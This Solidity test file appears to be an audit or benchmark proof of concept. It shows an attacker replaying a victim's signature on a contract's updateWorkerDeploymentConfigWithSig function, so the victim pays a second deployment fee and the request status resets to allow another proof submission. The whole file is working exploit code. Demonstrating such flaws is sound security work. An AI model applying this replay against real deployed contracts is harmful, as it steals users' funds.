// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_391_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address victim = vm.addr(0xA11CE);
        address attacker = address(0xB0B);
        address worker = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid = bytes32(uint256(0x1234));
        vm.prank(victim);
        bytes32 requestID = blueprint.createAgentWithToken(
            pid, "proposal", worker, "server", address(mockToken)
        );

        string memory config = "updatedConfig";
        (bytes memory sig, ) = generateSignature(pid, config, "app.crestal.network");

        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), pid, requestID, config, sig
        );

        vm.prank(worker);
        blueprint.submitProofOfDeployment(pid, requestID, "proof");

        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), pid, requestID, config, sig
        );

        assertEq(mockToken.balanceOf(victim), 800e18, "victim did not lose second payment");

        // Status was reset from GeneratedProof to Pickup, so the worker can submit proof again.
        vm.prank(worker);
        blueprint.submitProofOfDeployment(pid, requestID, "proof2");
    }
}
